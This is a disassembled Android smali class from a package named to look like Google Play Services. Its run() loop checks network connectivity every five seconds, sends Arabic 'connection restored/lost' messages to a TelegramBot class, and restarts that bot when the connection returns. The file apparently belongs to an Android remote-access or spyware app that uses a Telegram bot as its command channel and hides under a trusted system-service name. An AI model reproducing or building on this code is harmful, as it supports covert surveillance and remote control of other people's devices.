.class Lcom/google/android/gms/services/Features$45;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->monitorNetworkAndRetry()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 6784
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 6

    .prologue
    const/4 v2, 0x0

    .line 6787
    move v1, v2

    .line 6790
    :goto_0
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v3, "connectivity"

    invoke-virtual {v0, v3}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/net/ConnectivityManager;

    .line 6791
    invoke-virtual {v0}, Landroid/net/ConnectivityManager;->getActiveNetworkInfo()Landroid/net/NetworkInfo;

    move-result-object v0

    .line 6792
    if-eqz v0, :cond_1

    invoke-virtual {v0}, Landroid/net/NetworkInfo;->isConnected()Z

    move-result v0

    if-eqz v0, :cond_1

    const/4 v0, 0x1

    .line 6794
    :goto_1
    if-eqz v0, :cond_2

    if-nez v1, :cond_2

    .line 6796
    const-string v3, "\ud83d\udfe2 *[ NETWORK ]* \u062a\u0645 \u0627\u0633\u062a\u0639\u0627\u062f\u0629 \u0627\u0644\u0627\u062a\u0635\u0627\u0644 \u0628\u0627\u0644\u0625\u0646\u062a\u0631\u0646\u062a"

    invoke-static {v3}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6797
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->startBot()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 6804
    :cond_0
    :goto_2
    const-wide/16 v4, 0x1388

    :try_start_1
    invoke-static {v4, v5}, Ljava/lang/Thread;->sleep(J)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    move v1, v0

    .line 6805
    goto :goto_0

    :cond_1
    move v0, v2

    .line 6792
    goto :goto_1

    .line 6798
    :cond_2
    if-nez v0, :cond_0

    if-eqz v1, :cond_0

    .line 6800
    :try_start_2
    const-string v3, "\ud83d\udd34 *[ NETWORK ]* \u0627\u0646\u0642\u0637\u0639 \u0627\u0644\u0627\u062a\u0635\u0627\u0644 \u0628\u0627\u0644\u0625\u0646\u062a\u0631\u0646\u062a"

    invoke-static {v3}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0

    goto :goto_2

    .line 6788
    :catch_0
    move-exception v0

    move v0, v1

    :goto_3
    move v1, v0

    goto :goto_0

    :catch_1
    move-exception v1

    goto :goto_3
.end method
